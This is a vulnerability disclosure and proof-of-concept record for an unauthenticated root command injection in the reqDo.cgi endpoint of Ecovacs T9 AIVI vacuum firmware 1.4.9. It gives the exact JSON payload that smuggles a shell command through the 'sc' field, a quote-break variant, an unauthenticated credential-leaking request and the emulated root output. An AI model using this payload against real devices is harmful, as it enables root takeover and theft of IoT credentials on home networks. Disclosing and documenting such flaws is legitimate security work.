# Ecovacs T9 AIVI — unauthenticated /reqDo.cgi root RCE (CAN-2026-2043625)

**MITRE CAN:** CAN-2026-2043625
**Evidence date:** 2026-12-10 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

## Description (as submitted to MITRE)

The Ecovacs T9 AIVI robot vacuum firmware 1.4.9 (platform T9AF_px30) runs GoAhead 4.1.2 on all interfaces at TCP port 8888, started at boot by /etc/rc.d/goahead.sh with /etc/www/route.txt. The route table applies authentication only to /auth/basic/ and to the form login on /; the CGI route (extension=cgi, fcgi, mycgi) is not authenticated. POST /reqDo.cgi executes /etc/www/reqDo, which parses JSON commands selected by the "td" key (GetDevInfo, GetCredential, GetWCInfo, GetNetworkLog, SetFct, SetApConfig). The SetApConfig command copies the JSON fields sc, sck2 and lb unescaped into the shell command td="SetApConfig" SSID="%s" PASSPHRASE="%s" sc="%s" sck2="%s" lb="%s" followed by the hook script path, and runs it with popen() as root; SSID and passphrase are Base64-encoded but sc, sck2 and lb are not.

Verification (unmodified vendor firmware, unpacked from the official OTA package, executed in an aarch64 container with the vendor rootfs): an unauthenticated POST /reqDo.cgi with body {"td":"SetApConfig","s":"a","p":"b","sc":"$(id>/tmp/pwn_eco)","sck2":"2","lb":"3"} returns {"ret":"ok"} and /tmp/pwn_eco contains uid=0 gid=0(root) groups=0(root). A quote-break variant in sc also executes (uid=0). The unauthenticated command {"td":"GetDevInfo"} returns device identifiers and IoT credential fields (sn, mid, mach_pwd, wifi_mac, eco_iot, dj_joylink_iot, ali_feiyan_iot).

Impact: any host on the robot's network can execute arbitrary commands as root, read device credentials and persist, without any authentication. CVSS 3.1: AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8 High; AV:N would be 9.8). CWE-78 with a CWE-306 component.

Binaries: reqDo sha256 60c08cb0aa46d161d0336c4dc7592ff3f612bf72b6a8f941c78b51b872f15602; goahead sha256 4d952f6d87b25d5f9dc8a1b3bb5d3045e94d089eaefb6f0ed0ce04507296fdff; libgo.so sha256 49a13b16b938e468f51eff78f4e0700cc29dc629de2bd8ebfc7093cf5f6e41bf.

Dedup: the Ecovacs 2024-2025 batch (16 CVEs including CVE-2024-52331 and CVE-2025-30199, 52325, 52331, 11147, 12078) covers firmware signature, deterministic keys, BLE static keys, WiFi provisioning and TLS. No CVE covers GoAhead, port 8888, reqDo.cgi or the sc parameter (NVD keyword search and public web search, 2026-11-16).

Vendor notified at security@ecovacs.com on 2026-11-16. Proof with the full request and response transcript: https://github.com/waterhunter2000-svg/vulnerability-reports/issues/12


---

## Runtime PoC evidence

```
=== Ecovacs T9 AIVI (firmware 1.4.9) — GoAhead reqDo.cgi unauthenticated root RCE ===
Emulation: aarch64 container, vendor rootfs chroot, goahead 4.1.2 started with vendor rc.d/goahead.sh args
No credentials used in any request (no Authorization header).

--- 1) Unauthenticated GetDevInfo ---
HTTP/1.1 200 OK
Date: Mon Nov 16 10:57:33 2026
Transfer-Encoding: chunked
Connection: keep-alive
X-Frame-Options: SAMEORIGIN
Pragma: no-cache
Cache-Control: no-cache
connection:  close
Content-type: application/json

{"sn":"","mid":"","hw_arm":"","fw_arm":"","mach_pwd":"","wifi_mac":"","smart_type":["MQ_AP","WL_AP"],"iot_type":["eco_iot","dj_joylink_iot","ali_feiyan_iot"],"eco_iot":{"did":"","password":"","type":""},"dj_joylink_iot":{"uuid":"","mac":"","key":""},"ali_feiyan_iot":{"device_name":"","device_secret":"","product_key":""}}

--- 2) Unauthenticated SetApConfig command injection (command substitution in sc) ---
HTTP/1.1 200 OK
Date: Mon Nov 16 10:57:33 2026
Transfer-Encoding: chunked
Connection: keep-alive
X-Frame-Options: SAMEORIGIN
Pragma: no-cache
Cache-Control: no-cache
connection:  close
Content-type: application/json

{"ret":"ok"}

--- 3) Proof file written by root shell ---
uid=0 gid=0(root) groups=0(root)
cd05a8293805

--- 4) Second variant: quote break in sc ---
 sck2=2 lb=3 /etc/wifi/bumbee_hook.sh


uid=0 gid=0(root) groups=0(root)

--- 5) Route config (no auth on /action and on CGI route) ---
route uri=/action handler=action

route uri=/ extensions=jst,asp handler=jst
route uri=/ extension=cgi|fcgi|mycgi handler=cgi

route uri=/ methods=OPTIONS|TRACE handler=options
route uri=/auth/basic/ auth=basic abilities=create,edit,view
route uri=/ auth=form handler=continue redirect=401@/pub/login.html

--- 6) Startup command (binds all interfaces, no auth) ---
#!/bin/sh


load () {
    goahead -v -r /etc/www/route.txt -a /etc/www/auth.txt --home "/etc/www" web  'http://*:8888' &

}

unload () {
    killall goahead
}

case "$1" in
      start)
            load
             ;;
       stop)
            unload
             ;;
       restart)
            unload          
            load
             ;;
        *)
             echo "$0 <start/stop/restart>"
             ;;
esac
```
